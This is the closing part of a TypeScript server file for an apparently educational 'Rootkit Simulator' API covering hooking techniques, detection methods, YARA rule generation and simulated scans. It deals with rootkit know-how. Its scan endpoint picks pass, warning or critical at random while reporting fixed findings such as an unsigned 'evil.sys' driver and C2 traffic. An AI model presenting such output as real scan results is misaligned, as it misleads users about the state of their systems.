        return Response.json({
          rootkit,
          yaraDetection: yaraRule,
          relatedTechniques: HOOKING_TECHNIQUES.filter(h =>
            h.platform.some(p => rootkit.type === p || rootkit.type === 'both')
          ).slice(0, 5)
        }, { headers: corsHeaders });
      }

      // ===== HOOKING TECHNIQUES =====

      // Get all hooking techniques
      if (path === '/api/hooks' && method === 'GET') {
        const modeFilter = url.searchParams.get('mode');
        const platformFilter = url.searchParams.get('platform');

        let techniques = [...HOOKING_TECHNIQUES];
        if (modeFilter) techniques = techniques.filter(t => t.mode === modeFilter);
        if (platformFilter) techniques = techniques.filter(t => t.platform.includes(platformFilter as any));

        return Response.json({
          techniques,
          metadata: {
            total: techniques.length,
            modes: ['usermode', 'kernelmode'],
            categories: ['iat', 'eat', 'inline', 'ssdt', 'idt', 'sysenter', 'irp', 'filter']
          }
        }, { headers: corsHeaders });
      }

      // Get specific technique
      if (path.startsWith('/api/hooks/') && method === 'GET') {
        const techId = path.split('/')[3];
        const technique = HOOKING_TECHNIQUES.find(t => t.id === techId);

        if (!technique) {
          return Response.json({ error: 'Technique not found' }, { status: 404, headers: corsHeaders });
        }

        return Response.json({ success: true, data: technique }, { headers: corsHeaders });
      }

      // ===== DETECTION METHODS =====

      // Get detection methodologies
      if (path === '/api/detection' && method === 'GET') {
        return Response.json({ methods: DETECTION_METHODS }, { headers: corsHeaders });
      }

      // Run simulated scan
      if (path === '/api/scan' && method === 'POST') {
        const body = await req.json();
        const scanType = body.scanType || 'full';

        const scanChecks: ScanCheck[] = [
          {
            id: 'check-001',
            name: 'SSDT Integrity Check',
            category: 'kernel-integrity',
            status: Math.random() > 0.3 ? 'pass' : 'warning',
            details: 'KeServiceDescriptorTable shows potential modifications in 2 entries',
            severity: 80
          },
          {
            id: 'check-002',
            name: 'IDT Integrity Check',
            category: 'kernel-integrity',
            status: Math.random() > 0.7 ? 'warning' : 'pass',
            details: 'INT 1 handler points to non-standard location',
            severity: 90
          },
          {
            id: 'check-003',
            name: 'Process List Comparison',
            category: 'cross-view',
            status: Math.random() > 0.5 ? 'warning' : 'pass',
            details: 'Discrepancy found between API and direct syscall process listings',
            severity: 65
          },
          {
            id: 'check-004',
            name: 'Driver Signature Verification',
            category: 'integrity',
            status: Math.random() > 0.6 ? 'critical' : 'pass',
            details: 'Unsigned driver detected: evil.sys',
            severity: 95
          },
          {
            id: 'check-005',
            name: 'Inline Hook Detection',
            category: 'memory-scan',
            status: Math.random() > 0.6 ? 'warning' : 'pass',
            details: 'JMP [addr] pattern found at ntdll.dll!NtQueryDirectoryFile+0x0',
            severity: 75
          },
          {
            id: 'check-006',
            name: 'LKM Module Audit',
            category: 'linux-specific',
            status: body.platform === 'linux' ? (Math.random() > 0.5 ? 'warning' : 'pass') : 'info',
            details: 'Suspicious LKM loaded: hidden_module.ko',
            severity: 85
          },
          {
            id: 'check-007',
            name: 'Network Anomaly Detection',
            category: 'behavioral',
            status: Math.random() > 0.7 ? 'warning' : 'pass',
            details: 'Outbound connections to known C2 infrastructure detected',
            severity: 60
          },
          {
            id: 'check-008',
            name: 'System Service Analysis',
            category: 'behavioral',
            status: Math.random() > 0.8 ? 'critical' : 'pass',
            details: 'New service installed with suspicious characteristics',
            severity: 92
          }
        ];

        const summary = {
          totalChecks: scanChecks.length,
          passed: scanChecks.filter(c => c.status === 'pass').length,
          warnings: scanChecks.filter(c => c.status === 'warning').length,
          critical: scanChecks.filter(c => c.status === 'critical').length,
          riskScore: scanChecks.reduce((sum, c) => sum + (c.status === 'critical' ? 10 : c.status === 'warning' ? 5 : 0), 0)
        };

        const recommendations: string[] = [];
        if (summary.critical > 0) recommendations.push('IMMEDIATE: Isolate affected system and perform forensic analysis');
        if (summary.warnings > 2) recommendations.push('Perform full memory dump and offline analysis');
        if (summary.riskScore > 20) recommendations.push('Consider reimaging the system');
        recommendations.push('Implement preventive measures: PatchGuard, DSE, Secure Boot');

        return Response.json({
          scanId: `SCAN-${Date.now()}-${randomBytes(4).toString('hex')}`,
          timestamp: new Date().toISOString(),
          scanType,
          results: scanChecks,
          summary,
          recommendations
        }, { headers: corsHeaders });
      }

      // ===== YARA RULE GENERATOR =====

      // Generate YARA rule
      if (path === '/api/yara/generate/:type' && method === 'GET') {
        const rootkitType = path.split('/')[4];
        const rule = RootkitYARAGenerator.generateRule(rootkitType);
        return Response.json(rule, { headers: corsHeaders });
      }

      // ===== SIMULATION =====

      // Simulate rootkit technique
      if (path === '/api/simulate' && method === 'POST') {
        const body = await req.json();
        const technique = HOOKING_TECHNIQUES.find(t => t.id === body.techniqueId);

        if (!technique) {
          return Response.json({ error: 'Invalid technique ID' }, { status: 400, headers: corsHeaders });
        }

        const result: SimulationResult = {
          success: true,
          timestamp: new Date().toISOString(),
          technique: technique.name,
          description: technique.description,
          severity: technique.difficulty === 'expert' ? 'critical' :
                   technique.difficulty === 'advanced' ? 'high' :
                   technique.difficulty === 'intermediate' ? 'medium' : 'low',
          details: {
            platform: technique.platform.join(', '),
            mode: technique.mode,
            codeExample: technique.codeExample.substring(0, 500) + '...',
            detectionMethod: technique.detectionMethod,
            detectionDifficulty: technique.detectionDifficulty,
            realWorldUsage: technique.realWorldUsage
          },
          detectionMethods: [
            technique.detectionMethod,
            'Memory forensics can reveal hook locations',
            'Integrity checking may catch modifications',
            'Behavioral analysis might detect anomalies'
          ],
          mitigationSteps: [
            'Enable PatchGuard/DSE where applicable',
            'Use kernel callbacks for monitoring',
            'Deploy EDR with hook detection capabilities',
            'Regular memory forensics baselines'
          ]
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // Dashboard
      if (path === '/api/dashboard' && method === 'GET') {
        return Response.json({
          overview: {
            totalRootkits: REAL_ROOTKIT_DATABASE.length,
            totalTechniques: HOOKING_TECHNIQUES.length,
            totalDetectionMethods: DETECTION_METHODS.length,
            windowsRootkits: REAL_ROOTKIT_DATABASE.filter(r => r.type === 'windows').length,
            linuxRootkits: REAL_ROOTKIT_DATABASE.filter(r => r.type === 'linux').length,
            macosRootkits: REAL_ROOTKIT_DATABASE.filter(r => r.type === 'macos').length
          },
          topThreats: REAL_ROOTKIT_DATABASE
            .sort((a, b) => {
              const order = { critical: 4, high: 3, medium: 2, low: 1 };
              return (order[b.severity] || 0) - (order[a.severity] || 0);
            })
            .slice(0, 5)
            .map(r => ({ name: r.name, type: r.type, severity: r.severity, year: r.year })),
          recentActivity: [
            { event: 'Rootkit simulation completed', timestamp: new Date().toISOString(), type: 'info' },
            { event: 'Detection scan initiated', timestamp: new Date(Date.now() - 3600000).toISOString(), type: 'info' },
            { event: 'YARA rule generated', timestamp: new Date(Date.now() - 7200000).toISOString(), type: 'success' }
          ]
        }, { headers: corsHeaders });
      }

      // Default 404
      return Response.json({
        error: 'Endpoint not found',
        endpoints: [
          'GET /health',
          'GET /api/rootkits',
          'GET /api/rootkits/:name',
          'GET /api/hooks',
          'GET /api/hooks/:id',
          'GET /api/detection',
          'POST /api/scan',
          'GET /api/yara/generate/:type',
          'POST /api/simulate',
          'GET /api/dashboard'
        ]
      }, { status: 404, headers: corsHeaders });

    } catch (error) {
      console.error('Error:', error);
      return Response.json({
        error: 'Internal server error',
        message: error instanceof Error ? error.message : 'Unknown error'
      }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`👾 Rootkit Simulator running on http://localhost:${PORT}`);
console.log(`   Features: Technique Database, Hooking Explanation, Detection Methods`);
